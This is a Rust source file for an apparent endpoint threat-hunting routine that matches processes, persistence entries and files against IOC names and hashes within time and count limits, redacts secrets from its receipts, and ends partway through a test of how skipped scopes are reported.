use crate::envelope::VerifiedIntent;
pub use crate::hunt_walk::{
    classify_hash_candidate, is_interesting_file_magic, HashCandidateMode,
};
use crate::hunt_walk::{collect_dir_entries_bounded, hash_file_with_mode, RootWalkMeta};
use crate::receipt::{
    max_chunked_payload_bytes, redact_cmdline, redact_secret_text, sanitize_field, ArReceiptBody,
    HuntHitReceipt, HuntRootCoverageReceipt, MAX_RECEIPT_PART_BYTES,
};
use crate::target::HuntQuery;
use crate::{finish_outcome, stream_sha256_bounded, verified_body, EndpointHost, ExecutionOutcome};
use std::collections::{BTreeSet, HashMap, HashSet};
use std::path::Path;
use std::time::{Duration, Instant};
use vindex_ar_win32::HuntRootSpec;

pub const HUNT_DEFAULT_DEADLINE_SECS: u64 = 15;
pub const HUNT_PROCESS_HASH_BUDGET_SECS: u64 = 3;
pub const HUNT_AUTO_ROOT_TIME_MS: u64 = 2_500;
pub const MAX_HUNT_ROOTS: usize = 48;
pub const MAX_HUNT_TOTAL_FILES: usize = 4_000;
pub const MAX_HUNT_FILES_PER_ROOT: usize = 600;
pub const MAX_HUNT_METADATA_PER_ROOT: usize = 4_000;
pub const MAX_HUNT_DEPTH: usize = 4;
pub const MAX_HUNT_HITS: usize = 48;
pub const MAX_HUNT_HASH_BYTES: u64 = 64 * 1024 * 1024;
pub const MAX_HUNT_CONFIG_HASH_BYTES: u64 = 2 * 1024 * 1024;
pub const MAX_HUNT_RAW_BLOB_BYTES: u64 = 4 * 1024 * 1024;
pub const MAX_HUNT_PROCESSES: usize = 1_024;
pub const MAX_HUNT_PERSISTENCE: usize = 2_048;
pub(crate) const MAX_SKIPPED_SCOPES: usize = 32;

#[derive(Debug, Clone)]
pub struct HuntLimits {
    pub deadline: Duration,
    pub process_hash_budget: Duration,
    pub auto_root_time_budget: Duration,
    pub max_roots: usize,
    pub max_total_files: usize,
    pub max_files_per_root: usize,
    pub max_metadata_per_root: usize,
    pub max_depth: usize,
    pub max_hits: usize,
    pub max_hash_bytes: u64,
    pub max_raw_blob_bytes: u64,
    pub max_processes: usize,
    pub max_persistence: usize,
}

impl Default for HuntLimits {
    fn default() -> Self {
        Self {
            deadline: Duration::from_secs(HUNT_DEFAULT_DEADLINE_SECS),
            process_hash_budget: Duration::from_secs(HUNT_PROCESS_HASH_BUDGET_SECS),
            auto_root_time_budget: Duration::from_millis(HUNT_AUTO_ROOT_TIME_MS),
            max_roots: MAX_HUNT_ROOTS,
            max_total_files: MAX_HUNT_TOTAL_FILES,
            max_files_per_root: MAX_HUNT_FILES_PER_ROOT,
            max_metadata_per_root: MAX_HUNT_METADATA_PER_ROOT,
            max_depth: MAX_HUNT_DEPTH,
            max_hits: MAX_HUNT_HITS,
            max_hash_bytes: MAX_HUNT_HASH_BYTES,
            max_raw_blob_bytes: MAX_HUNT_RAW_BLOB_BYTES,
            max_processes: MAX_HUNT_PROCESSES,
            max_persistence: MAX_HUNT_PERSISTENCE,
        }
    }
}

fn contains_ci(haystack: &str, needle: &str) -> bool {
    haystack
        .to_ascii_lowercase()
        .contains(&needle.to_ascii_lowercase())
}

struct HuntAccum {
    hits: Vec<HuntHitReceipt>,
    seen_hits: HashSet<(String, String)>,
    checked_scopes: Vec<String>,
    root_coverage: Vec<HuntRootCoverageReceipt>,
    reasons: BTreeSet<&'static str>,
    skipped_scopes: Vec<String>,
    skipped_count: usize,
    scan_truncated: bool,
    deadline_reached: bool,
    scanned_processes: usize,
    scanned_persistence: usize,
    scanned_files: usize,
    hashed_files: usize,
    roots_discovered: usize,
    roots_completed: usize,
}

impl HuntAccum {
    fn new() -> Self {
        Self {
            hits: Vec::new(),
            seen_hits: HashSet::new(),
            checked_scopes: Vec::new(),
            root_coverage: Vec::new(),
            reasons: BTreeSet::new(),
            skipped_scopes: Vec::new(),
            skipped_count: 0,
            scan_truncated: false,
            deadline_reached: false,
            scanned_processes: 0,
            scanned_persistence: 0,
            scanned_files: 0,
            hashed_files: 0,
            roots_discovered: 0,
            roots_completed: 0,
        }
    }

    fn push_hit_unique(&mut self, hit: HuntHitReceipt, max_hits: usize) -> bool {
        let key = (hit.kind.clone(), hit.location.to_ascii_lowercase());
        if !self.seen_hits.insert(key) {
            return false;
        }
        if self.hits.len() >= max_hits {
            self.mark_truncated("hit_cap");
            return false;
        }
        self.hits.push(hit);
        true
    }

    fn mark_truncated(&mut self, reason: &'static str) {
        self.scan_truncated = true;
        self.reasons.insert(reason);
    }

    fn record_skip(&mut self, reason: &'static str, scope: &str) {
        self.mark_truncated(reason);
        self.skipped_count = self.skipped_count.saturating_add(1);
        if self.skipped_scopes.len() < MAX_SKIPPED_SCOPES {
            let formatted = if scope.contains(':') && scope.starts_with(reason) {
                sanitize_field(scope, 200)
            } else {
                sanitize_field(&format!("{reason}:{scope}"), 200)
            };
            if !self.skipped_scopes.contains(&formatted) {
                self.skipped_scopes.push(formatted);
            }
        }
    }

    fn mark_deadline(&mut self) {
        self.deadline_reached = true;
        self.scan_truncated = true;
        self.reasons.insert("deadline_reached");
    }
}

fn is_standard_os_process_image(path: &str) -> bool {
    let low = path.to_ascii_lowercase();
    low.starts_with(r"c:\windows\")
        || low.starts_with(r"c:\program files\")
        || low.starts_with(r"c:\program files (x86)\")
        || low.starts_with("/usr/")
        || low.starts_with("/bin/")
        || low.starts_with("/sbin/")
        || low.starts_with("/lib/")
        || low.starts_with("/lib64/")
        || low.starts_with("/snap/")
}

fn is_under_extra_roots(path: &str, extra_roots: &[String]) -> bool {
    let low = path.to_ascii_lowercase();
    extra_roots.iter().any(|r| {
        let rlow = r.trim_end_matches(['\\', '/']).to_ascii_lowercase();
        low == rlow
            || (low.starts_with(&rlow)
                && matches!(low.as_bytes().get(rlow.len()), Some(b'\\' | b'/')))
    })
}

fn scan_processes_phase(
    query: &HuntQuery,
    host: &dyn EndpointHost,
    limits: &HuntLimits,
    deadline: Instant,
    acc: &mut HuntAccum,
) {
    if query.name.is_none() && query.parent.is_none() && query.sha256.is_none() {
        return;
    }
    acc.checked_scopes.push("processes".to_string());
    if Instant::now() >= deadline {
        acc.mark_deadline();
        return;
    }
    let proc_res = match host.enumerate_hunt_processes(limits.max_processes) {
        Ok(res) => res,
        Err(_) => {
            acc.mark_truncated("process_enum_failed");
            return;
        }
    };
    if proc_res.truncated {
        if proc_res.truncation_reasons.is_empty() {
            acc.mark_truncated("process_cap");
        } else {
            for r in &proc_res.truncation_reasons {
                acc.mark_truncated(r);
            }
        }
    }
    for scope in &proc_res.skipped_scopes {
        let reason = scope
            .split_once(':')
            .map(|(r, _)| match r {
                "process_cmdline_cap" => "process_cmdline_cap",
                "process_status_cap" => "process_status_cap",
                "process_unreadable" => "process_unreadable",
                "process_cap" => "process_cap",
                _ => "process_cap",
            })
            .unwrap_or("process_cap");
        acc.record_skip(reason, scope);
    }
    let procs = proc_res.entries;
    acc.scanned_processes = procs.len();

    let by_pid: HashMap<u32, String> = procs
        .iter()
        .map(|p| {
            let label = if !p.image_path.is_empty() {
                p.image_path.clone()
            } else {
                p.exe_name.clone()
            };
            (p.pid, label)
        })
        .collect();
    let proc_hash_deadline = deadline.min(Instant::now() + limits.process_hash_budget);
    let mut hash_cache: HashMap<String, Option<String>> = HashMap::new();
    let mut hash_budget_hit = false;

    for p in &procs {
        if Instant::now() >= deadline {
            acc.mark_deadline();
            break;
        }
        let img = if !p.image_path.is_empty() {
            &p.image_path
        } else {
            &p.exe_name
        };
        let parent_name = by_pid.get(&p.ppid).map(String::as_str).unwrap_or("");
        let name_hit = query
            .name
            .as_deref()
            .is_some_and(|n| contains_ci(img, n) || contains_ci(&p.cmd_line, n));
        let parent_hit = query
            .parent
            .as_deref()
            .is_some_and(|par| contains_ci(parent_name, par));

        let mut sha_out = None;
        let mut sha_hit = false;
        if let Some(want_sha) = query.sha256.as_deref() {
            let should_hash_proc = !p.image_path.is_empty()
                && (name_hit
                    || !is_standard_os_process_image(&p.image_path)
                    || is_under_extra_roots(&p.image_path, &query.extra_roots));
            if should_hash_proc && !hash_budget_hit {
                if Instant::now() >= proc_hash_deadline {
                    hash_budget_hit = true;
                    acc.mark_truncated("process_hash_budget");
                } else {
                    let cache_key = p.image_path.to_ascii_lowercase();
                    let cached = if let Some(found) = hash_cache.get(&cache_key) {
                        found.clone()
                    } else {
                        let computed = match host.open_hunt_file(Path::new(&p.image_path)) {
                            Ok(mut f) => match stream_sha256_bounded(
                                &mut f,
                                limits.max_hash_bytes,
                                proc_hash_deadline,
                            ) {
                                Ok(h) => {
                                    acc.hashed_files += 1;
                                    Some(h)
                                }
                                Err("hash_timeout") => {
                                    hash_budget_hit = true;
                                    if Instant::now() >= deadline {
                                        acc.mark_deadline();
                                    } else {
                                        acc.mark_truncated("process_hash_budget");
                                    }
                                    None
                                }
                                Err("file_too_large") => {
                                    acc.record_skip("hash_size_cap", &p.image_path);
                                    None
                                }
                                Err(_) => {
                                    acc.record_skip("file_unreadable", &p.image_path);
                                    None
                                }
                            },
                            Err(e) => {
                                let code = if e == "reparse_target_mismatch" {
                                    "reparse_skipped"
                                } else {
                                    "file_unreadable"
                                };
                                acc.record_skip(code, &p.image_path);
                                None
                            }
                        };
                        hash_cache.insert(cache_key, computed.clone());
                        computed
                    };
                    if let Some(h) = cached {
                        if h.eq_ignore_ascii_case(want_sha) {
                            sha_hit = true;
                        }
                        sha_out = Some(h);
                    }
                }
            }
        }

        if name_hit || parent_hit || sha_hit {
            let subtype = if sha_hit {
                "process_hash"
            } else if parent_hit {
                "process_parent"
            } else {
                "process_name"
            };
            let safe_cmd = redact_cmdline(&p.cmd_line);
            let detail = sanitize_field(
                &format!("img={img} parent={parent_name} cmd={safe_cmd}"),
                256,
            );
            acc.push_hit_unique(
                HuntHitReceipt {
                    kind: "process".to_string(),
                    subtype: subtype.to_string(),
                    location: format!("pid={}", p.pid),
                    detail,
                    sha256: sha_out,
                },
                limits.max_hits,
            );
        }
    }
}

/// Extract only matching line(s) from multi-line file-based persistence and redact secrets (F4).
fn format_persistence_hit_detail(subtype: &str, raw_detail: &str, terms: &[&str]) -> String {
    if subtype == "ssh_authorized_keys" {
        return redact_secret_text(raw_detail, 256);
    }
    let is_file_backed = matches!(
        subtype,
        "shell_profile" | "cron" | "systemd_unit" | "systemd_user_unit" | "ld_preload"
    );
    if is_file_backed {
        let mut matched_lines: Vec<String> = Vec::new();
        for line in raw_detail.lines() {
            let trimmed = line.trim();
            if trimmed.is_empty() {
                continue;
            }
            if terms.iter().any(|t| contains_ci(trimmed, t)) {
                matched_lines.push(redact_secret_text(trimmed, 160));
                if matched_lines.len() >= 3 {
                    break;
                }
            }
        }
        if !matched_lines.is_empty() {
            return sanitize_field(&matched_lines.join(" ; "), 256);
        }
        // Location matched (e.g. filename like `.bashrc`), not a line inside the file:
        // never emit raw file text that could carry unrelated env secrets (F4).
        return format!("matched_path_only (lines={})", raw_detail.lines().count());
    }
    redact_secret_text(raw_detail, 256)
}

fn scan_persistence_phase(
    query: &HuntQuery,
    host: &dyn EndpointHost,
    limits: &HuntLimits,
    deadline: Instant,
    acc: &mut HuntAccum,
) {
    let p_terms: Vec<&str> = query
        .persist
        .as_deref()
        .into_iter()
        .chain(query.name.as_deref())
        .collect();
    if p_terms.is_empty() {
        return;
    }
    acc.checked_scopes.push("persistence".to_string());
    if Instant::now() >= deadline {
        acc.mark_deadline();
        return;
    }
    let res = host.collect_hunt_persistence(deadline, limits.max_persistence);
    acc.scanned_persistence = res.scanned;
    if res.deadline_hit {
        acc.mark_deadline();
    } else if res.truncated {
        if res.truncation_reasons.is_empty() {
            acc.mark_truncated("persistence_cap");
        } else {
            for r in &res.truncation_reasons {
                acc.mark_truncated(r);
            }
        }
    }
    for scope in &res.skipped_scopes {
        let reason = scope
            .split_once(':')
            .map(|(r, _)| match r {
                "reparse_skipped" => "reparse_skipped",
                "user_dir_cap" => "user_dir_cap",
                "persist_dir_cap" => "persist_dir_cap",
                "persist_file_cap" => "persist_file_cap",
                "persist_byte_cap" => "persist_byte_cap",
                "persist_unreadable" => "persist_unreadable",
                "registry_subkey_cap" => "registry_subkey_cap",
                "registry_value_cap" => "registry_value_cap",
                "registry_value_size_cap" => "registry_value_size_cap",
                "registry_unreadable" => "registry_unreadable",
                "depth_cap" => "depth_cap",
                _ => "persistence_cap",
            })
            .unwrap_or("persistence_cap");
        acc.record_skip(reason, scope);
    }

    for entry in res.entries {
        if Instant::now() >= deadline {
            acc.mark_deadline();
            break;
        }
        let matched = p_terms
            .iter()
            .any(|t| contains_ci(&entry.location, t) || contains_ci(&entry.detail, t));
        if matched {
            let safe_detail = format_persistence_hit_detail(entry.subtype, &entry.detail, &p_terms);
            acc.push_hit_unique(
                HuntHitReceipt {
                    kind: "persistence".to_string(),
                    subtype: entry.subtype.to_string(),
                    location: sanitize_field(&entry.location, 256),
                    detail: safe_detail,
                    sha256: None,
                },
                limits.max_hits,
            );
        }
    }
}

fn push_incomplete_root(
    acc: &mut HuntAccum,
    root: String,
    priority: u8,
    files_skipped: usize,
    deadline_reached: bool,
) {
    acc.root_coverage.push(HuntRootCoverageReceipt {
        root,
        priority,
        files_discovered: 0,
        files_scanned: 0,
        files_hashed: 0,
        files_skipped,
        hits: 0,
        truncated: true,
        deadline_reached,
        completed: false,
    });
}

enum FileHashStep {
    Hashed { sha: String, matched: bool },
    NotCandidate,
    Skipped { reason: &'static str },
    Timeout { hit_global_deadline: bool },
}

fn evaluate_file_hash_step(
    fp: &Path,
    size: u64,
    name_hit: bool,
    want_sha: &str,
    host: &dyn EndpointHost,
    limits: &HuntLimits,
    deadlines: (Instant, Instant),
) -> FileHashStep {
    let (root_deadline, global_deadline) = deadlines;
    let mode = classify_hash_candidate(fp, size, name_hit, limits);
    match mode {
        HashCandidateMode::SkipNonCandidate => return FileHashStep::NotCandidate,
        HashCandidateMode::SkipOversize => {
            return FileHashStep::Skipped {
                reason: "hash_size_cap",
            };
        }
        HashCandidateMode::Direct | HashCandidateMode::MagicProbe => {}
    }
    let mut f = match host.open_hunt_file(fp) {
        Ok(fh) => fh,
        Err(e) => {
            let reason = if e == "reparse_target_mismatch" {
                "reparse_skipped"
            } else {
                "file_unreadable"
            };
            return FileHashStep::Skipped { reason };
        }
    };
    match hash_file_with_mode(&mut f, mode, limits.max_hash_bytes, root_deadline) {
        Ok(Some(h)) => {
            let matched = h.eq_ignore_ascii_case(want_sha);
            FileHashStep::Hashed { sha: h, matched }
        }
        Ok(None) => FileHashStep::NotCandidate,
        Err("hash_timeout") => FileHashStep::Timeout {
            hit_global_deadline: Instant::now() >= global_deadline,
        },
        Err("file_too_large") => FileHashStep::Skipped {
            reason: "hash_size_cap",
        },
        Err(_) => FileHashStep::Skipped {
            reason: "file_unreadable",
        },
    }
}

fn scan_single_root(
    spec: &HuntRootSpec,
    query: &HuntQuery,
    host: &dyn EndpointHost,
    limits: &HuntLimits,
    deadline: Instant,
    acc: &mut HuntAccum,
) {
    let root_label = sanitize_field(&spec.path.to_string_lossy(), 200);
    if Instant::now() >= deadline {
        acc.mark_deadline();
        push_incomplete_root(acc, root_label, spec.priority, 1, true);
        return;
    }
    if acc.scanned_files >= limits.max_total_files {
        acc.record_skip("total_file_cap", &root_label);
        push_incomplete_root(acc, root_label, spec.priority, 1, false);
        return;
    }
    if acc.hits.len() >= limits.max_hits {
        acc.record_skip("hit_cap", &root_label);
        push_incomplete_root(acc, root_label, spec.priority, 1, false);
        return;
    }

    acc.checked_scopes.push(format!("files:{root_label}"));
    let root_deadline = if spec.priority == 0 {
        deadline
    } else {
        deadline.min(Instant::now() + limits.auto_root_time_budget)
    };
    let mut walk = RootWalkMeta {
        entries: Vec::new(),
        metadata_truncated: false,
        depth_truncated: false,
        deadline_hit: false,
        unreadable_dirs: 0,
        unreadable_entries: 0,
        reparse_skipped: 0,
        excluded_dirs: 0,
        skipped_scopes: Vec::new(),
    };
    collect_dir_entries_bounded(&spec.path, 0, limits, root_deadline, &mut walk);

    walk.entries.sort_by(|a, b| {
        b.2.cmp(&a.2).then_with(|| {
            a.0.to_string_lossy()
                .to_ascii_lowercase()
                .cmp(&b.0.to_string_lossy().to_ascii_lowercase())
        })
    });

    let files_discovered = walk.entries.len();
    let remaining_total = limits.max_total_files.saturating_sub(acc.scanned_files);
    let root_budget = limits.max_files_per_root.min(remaining_total);

    let mut root_truncated = walk.metadata_truncated
        || walk.depth_truncated
        || walk.deadline_hit
        || walk.unreadable_dirs > 0
        || walk.unreadable_entries > 0
        || walk.reparse_skipped > 0
        || walk.excluded_dirs > 0;
    let mut root_deadline_hit = walk.deadline_hit && Instant::now() >= deadline;
    let mut root_skipped =
        walk.unreadable_dirs + walk.unreadable_entries + walk.reparse_skipped + walk.excluded_dirs;

    if walk.metadata_truncated {
        acc.record_skip("root_metadata_cap", &root_label);
    }
    if walk.depth_truncated {
        acc.mark_truncated("depth_cap");
    }
    if walk.unreadable_dirs > 0 {
        acc.mark_truncated("root_unreadable");
    }
    if walk.unreadable_entries > 0 {
        acc.mark_truncated("entry_unreadable");
    }
    if walk.reparse_skipped > 0 {
        acc.mark_truncated("reparse_skipped");
    }
    if walk.excluded_dirs > 0 {
        acc.mark_truncated("defender_excluded");
    }
    for scope in &walk.skipped_scopes {
        let reason = scope
            .split_once(':')
            .map(|(r, _)| match r {
                "root_unreadable" => "root_unreadable",
                "entry_unreadable" => "entry_unreadable",
                "reparse_skipped" => "reparse_skipped",
                "defender_excluded" => "defender_excluded",
                "depth_cap" => "depth_cap",
                _ => "root_unreadable",
            })
            .unwrap_or("root_unreadable");
        acc.record_skip(reason, scope);
    }
    if walk.deadline_hit {
        if Instant::now() >= deadline {
            acc.mark_deadline();
        } else {
            acc.record_skip("root_time_cap", &root_label);
        }
    }
    if files_discovered > root_budget {
        root_truncated = true;
        let cap_reason = if remaining_total < limits.max_files_per_root {
            "total_file_cap"
        } else {
            "root_file_cap"
        };
        acc.record_skip(cap_reason, &root_label);
    }

    let mut root_scanned = 0usize;
    let mut root_hashed = 0usize;
    let mut root_hits = 0usize;

    for (fp, size, _) in walk.entries.into_iter().take(root_budget) {
        let now = Instant::now();
        if now >= deadline {
            root_deadline_hit = true;
            root_truncated = true;
            acc.mark_deadline();
            break;
        }
        if now >= root_deadline {
            root_truncated = true;
            acc.record_skip("root_time_cap", &root_label);
            break;
        }
        if acc.hits.len() >= limits.max_hits {
            root_truncated = true;
            acc.record_skip("hit_cap", &root_label);
            break;
        }
        root_scanned += 1;
        acc.scanned_files += 1;

        let fp_str = fp.to_string_lossy().into_owned();
        let name_hit = query.name.as_deref().is_some_and(|n| contains_ci(&fp_str, n));
        let mut sha_out = None;
        let mut sha_hit = false;

        if let Some(want_sha) = query.sha256.as_deref() {
            match evaluate_file_hash_step(
                &fp,
                size,
                name_hit,
                want_sha,
                host,
                limits,
                (root_deadline, deadline),
            ) {
                FileHashStep::Hashed { sha, matched } => {
                    root_hashed += 1;
                    acc.hashed_files += 1;
                    sha_hit = matched;
                    sha_out = Some(sha);
                }
                FileHashStep::NotCandidate => {}
                FileHashStep::Skipped { reason } => {
                    root_skipped += 1;
                    root_truncated = true;
                    acc.record_skip(reason, &fp_str);
                }
                FileHashStep::Timeout {
                    hit_global_deadline,
                } => {
                    root_truncated = true;
                    if hit_global_deadline {
                        root_deadline_hit = true;
                        acc.mark_deadline();
                    } else {
                        acc.record_skip("root_time_cap", &root_label);
                    }
                    break;
                }
            }
        }

        if (name_hit || sha_hit)
            && acc.push_hit_unique(
                HuntHitReceipt {
                    kind: if sha_hit { "file_hash" } else { "file_name" }.to_string(),
                    subtype: if sha_hit && name_hit {
                        "hash_and_name"
                    } else if sha_hit {
                        "exact_sha256"
                    } else {
                        "path_substring"
                    }
                    .to_string(),
                    location: sanitize_field(&fp_str, 256),
                    detail: format!("size={size}"),
                    sha256: sha_out,
                },
                limits.max_hits,
            )
        {
            root_hits += 1;
        }
    }

    let uncapped_dropped = files_discovered.saturating_sub(root_scanned);
    let total_root_skipped = root_skipped.saturating_add(uncapped_dropped);
    let completed = !root_truncated && !root_deadline_hit && total_root_skipped == 0;
    if completed {
        acc.roots_completed += 1;
    }
    acc.root_coverage.push(HuntRootCoverageReceipt {
        root: root_label,
        priority: spec.priority,
        files_discovered,
        files_scanned: root_scanned,
        files_hashed: root_hashed,
        files_skipped: total_root_skipped,
        hits: root_hits,
        truncated: root_truncated || total_root_skipped > 0,
        deadline_reached: root_deadline_hit,
        completed,
    });
}

fn canonical_body_len(body: &ArReceiptBody) -> usize {
    serde_json::to_value(body)
        .ok()
        .and_then(|v| serde_json::to_string(&v).ok())
        .map(|s| s.len())
        .unwrap_or(usize::MAX)
}

fn mark_body_chunk_truncated(body: &mut ArReceiptBody) {
    body.scan_truncated = Some(true);
    body.clean = Some(false);
    body.status = "partial".to_string();
    let reasons = body.truncation_reasons.get_or_insert_with(Vec::new);
    if !reasons.iter().any(|r| r == "receipt_chunk_cap") {
        reasons.push("receipt_chunk_cap".to_string());
    }
}

fn trim_hunt_to_chunk_budget(body: &mut ArReceiptBody, has_hmac: bool) {
    let budget = max_chunked_payload_bytes(body, has_hmac, MAX_RECEIPT_PART_BYTES);
    if budget == 0 {
        mark_body_chunk_truncated(body);
        return;
    }
    while canonical_body_len(body) > budget {
        if let Some(scopes) = body.checked_scopes.as_mut() {
            if !scopes.is_empty() {
                scopes.pop();
                continue;
            }
        }
        if let Some(cov) = body.root_coverage.as_mut() {
            if cov.len() > 1 {
                cov.pop();
                mark_body_chunk_truncated(body);
                continue;
            }
        }
        if let Some(hits) = body.hits.as_mut() {
            if hits.len() > 1 {
                hits.pop();
                body.hit_count = Some(hits.len());
                mark_body_chunk_truncated(body);
                continue;
            }
        }
        mark_body_chunk_truncated(body);
        break;
    }
}

pub fn run_hunt_ioc(
    verified: &VerifiedIntent,
    alert_id: &str,
    query: &HuntQuery,
    host: &dyn EndpointHost,
    hmac_key: Option<&[u8; 32]>,
) -> ExecutionOutcome {
    let limits = host.hunt_limits();
    let deadline = Instant::now() + limits.deadline;
    let mut acc = HuntAccum::new();

    // 1. Live processes + parent chain IOCs.
    scan_processes_phase(query, host, &limits, deadline, &mut acc);

    // 2. Persistence IOCs (registry, COM, tasks, services, IIS, cron, systemd, ld.so.preload, ssh).
    scan_persistence_phase(query, host, &limits, deadline, &mut acc);

    // 3. Generic bounded filesystem walk when sha256 or name IOC is requested.
    if query.sha256.is_some() || query.name.is_some() {
        let discovery = host.discover_hunt_roots(&query.extra_roots, limits.max_roots);
        acc.roots_discovered = discovery
            .total_discovered
            .saturating_add(discovery.unavailable_extra_roots.len());
        if discovery.truncated {
            if discovery.truncation_reasons.is_empty() {
                acc.mark_truncated("root_count_cap");
            } else {
                for r in &discovery.truncation_reasons {
                    acc.mark_truncated(r);
                }
            }
        }
        for scope in &discovery.skipped_scopes {
            let reason = scope
                .split_once(':')
                .map(|(r, _)| match r {
                    "user_dir_cap" => "user_dir_cap",
                    "root_unreadable" => "root_unreadable",
                    "root_count_cap" => "root_count_cap",
                    "reparse_skipped" => "reparse_skipped",
                    _ => "root_count_cap",
                })
                .unwrap_or("root_count_cap");
            acc.record_skip(reason, scope);
        }
        // F2: never silently drop unavailable caller-supplied extra_roots.
        for (raw_root, reason) in &discovery.unavailable_extra_roots {
            let label = sanitize_field(raw_root, 200);
            acc.record_skip(reason, &label);
            push_incomplete_root(&mut acc, label, 0, 1, false);
        }
        for spec in &discovery.roots {
            scan_single_root(spec, query, host, &limits, deadline, &mut acc);
        }
    }

    // F1/F2/F4 invariant: any truncation, deadline, skipped scope, or incomplete root
    // makes the receipt partial with clean=false.
    let truncated_any = acc.scan_truncated
        || acc.deadline_reached
        || acc.skipped_count > 0
        || !acc.skipped_scopes.is_empty()
        || acc.roots_completed < acc.roots_discovered;
    let hit_count = acc.hits.len();
    let clean = hit_count == 0 && !truncated_any;
    let status = if truncated_any { "partial" } else { "ok" };

    let mut body = verified_body(verified, alert_id, "hunt_ioc", true, status);
    body.ocsf_class_uids = vec![6007];
    body.os = Some(host.hunt_os_name().to_string());
    body.hit_count = Some(hit_count);
    body.clean = Some(clean);
    body.scan_truncated = Some(truncated_any);
    body.deadline_reached = Some(acc.deadline_reached);
    body.truncation_reasons = Some(acc.reasons.into_iter().map(str::to_string).collect());
    body.skipped_scopes = Some(acc.skipped_scopes);
    body.skipped_count = Some(acc.skipped_count);
    body.roots_discovered = Some(acc.roots_discovered);
    body.roots_completed = Some(acc.roots_completed);
    body.root_coverage = Some(acc.root_coverage);
    body.checked_scopes = Some(acc.checked_scopes);
    body.scanned_processes = Some(acc.scanned_processes);
    body.scanned_persistence = Some(acc.scanned_persistence);
    body.scanned_files = Some(acc.scanned_files);
    body.hashed_files = Some(acc.hashed_files);
    body.hits = Some(acc.hits);

    trim_hunt_to_chunk_budget(&mut body, hmac_key.is_some());
    finish_outcome(0, true, None, body, hmac_key)
}

#[cfg(test)]
mod r_hunt1_engine_tests {
    use super::*;
    use crate::envelope::CompiledAction;
    use std::fs::{self, File};
    use vindex_ar_win32::{
        AuthenticodeInfo, HuntDiscoveryResult, HuntPersistenceEntry, HuntPersistenceResult,
        HuntProcessEnumResult, ProcessModulesSnapshot, ProcessSocket, ProcessTreeSnapshot,
        TcpOwner,
    };

    struct TestHost {
        disc: HuntDiscoveryResult,
        pers: HuntPersistenceResult,
        limits: HuntLimits,
        locked_name: Option<String>,
    }

    impl EndpointHost for TestHost {
        fn open_verified_file(&self, _: &str) -> Result<(File, String), &'static str> { Err("unused") }
        fn read_zone_identifier(&self, _: &File) -> Option<String> { None }
        fn verify_authenticode(&self, _: &str, _: Option<&File>) -> AuthenticodeInfo { AuthenticodeInfo::default() }
        fn lookup_tcp_owner(&self, _: std::net::IpAddr) -> Result<Option<TcpOwner>, &'static str> { Err("unused") }
        fn enumerate_process_modules(&self, _: u32, _: u64) -> Result<ProcessModulesSnapshot, &'static str> { Err("unused") }
        fn snapshot_process_tree(&self, _: u32, _: u8, _: usize) -> Result<ProcessTreeSnapshot, &'static str> { Err("unused") }
        fn list_sockets_for_pids(&self, _: &[u32], _: usize) -> Result<(Vec<ProcessSocket>, bool), &'static str> { Err("unused") }
        fn hunt_limits(&self) -> HuntLimits { self.limits.clone() }
        fn discover_hunt_roots(&self, _: &[String], _: usize) -> HuntDiscoveryResult { self.disc.clone() }
        fn enumerate_hunt_processes(&self, _: usize) -> Result<HuntProcessEnumResult, &'static str> { Ok(HuntProcessEnumResult::default()) }
        fn collect_hunt_persistence(&self, _: Instant, _: usize) -> HuntPersistenceResult { self.pers.clone() }
        fn open_hunt_file(&self, path: &Path) -> Result<File, &'static str> {
            if let Some(lock) = &self.locked_name {
                if path.to_string_lossy().contains(lock) {
                    return Err("open_failed");
                }
            }
            vindex_ar_win32::open_hunt_file(path)
        }
    }

    fn run_q(host: &TestHost, q: HuntQuery) -> serde_json::Value {
        let intent = VerifiedIntent {
            action: CompiledAction::HuntIoc(q.clone()),
            target: "sha256=-,name=x,persist=-,parent=-".into(),
            tenant_uuid: "00000000-0000-4000-8000-000000000001".into(),
            wazuh_instance_id: "wazuh-primary".into(),
            enrollment_ref: format!("sha256:{}", "a".repeat(64)),
            agent_id: "007".into(),
            execution_id: "11111111-2222-4333-8444-555555555555".into(),
            nonce: "0".repeat(32),
            issued_at: 1_765_600_000,
            expires_at: 1_765_600_120,
            key_id: "ed25519:0123456789abcdef".into(),
            intent_sha256: "b".repeat(64),
        };
        let out = run_hunt_ioc(&intent, "a1", &q, host, None);
        serde_json::from_str(&out.receipt_lines[0]).unwrap()
    }

    #[test]
    fn f1_all_skip_classes_f2_extra_root_and_f4_secret_redaction() {
        let base = std::env::temp_dir().join(format!("vindex-rhunt1-eng-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        let q_hash = HuntQuery { sha256: Some("f".repeat(64)), name: None, persist: None, parent: None, extra_roots: vec![] };

        // 1) F1 chmod 000 dir holding target -> partial, clean=false, root_unreadable named.
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let r_perm = base.join("perm_root");
            let secret_sub = r_perm.join("locked_dir");
            fs::create_dir_all(&secret_sub).unwrap();
            fs::write(secret_sub.join("drop.exe"), b"MZpayload").unwrap();
            fs::set_permissions(&secret_sub, fs::Permissions::from_mode(0o000)).unwrap();
            let h = TestHost {
                disc: HuntDiscoveryResult { roots: vec![HuntRootSpec { path: r_perm.clone(), priority: 1 }], total_discovered: 1, ..Default::default() },
                pers: HuntPersistenceResult::default(), limits: HuntLimits::default(), locked_name: None,
            };
            let v = run_q(&h, q_hash.clone());
            fs::set_permissions(&secret_sub, fs::Permissions::from_mode(0o755)).unwrap();
            assert_eq!((&v["status"], &v["clean"], &v["scan_truncated"]), (&serde_json::json!("partial"), &serde_json::json!(false), &serde_json::json!(true)));
            assert!(v["truncation_reasons"].as_array().unwrap().iter().any(|r| r == "root_unreadable"));
            assert!(v["skipped_scopes"].as_array().unwrap().iter().any(|s| s.as_str().unwrap_or("").contains("locked_dir")));
        }

        // 2) F1 locked/unreadable file -> partial, clean=false, file_unreadable named.
        let r_lock = base.join("lock_root");
        fs::create_dir_all(&r_lock).unwrap();
        fs::write(r_lock.join("locked_target.exe"), b"MZpayload").unwrap();
        let h_lock = TestHost {
            disc: HuntDiscoveryResult { roots: vec![HuntRootSpec { path: r_lock, priority: 1 }], total_discovered: 1, ..Default::default() },
            pers: HuntPersistenceResult::default(), limits: HuntLimits::default(), locked_name: Some("locked_target.exe".into()),
        };
        let v_lock = run_q(&h_lock, q_hash.clone());
        assert_eq!((&v_lock["status"], &v_lock["clean"]), (&serde_json::json!("partial"), &serde_json::json!(false)));
        assert!(v_lock["truncation_reasons"].as_array().unwrap().iter().any(|r| r == "file_unreadable"));
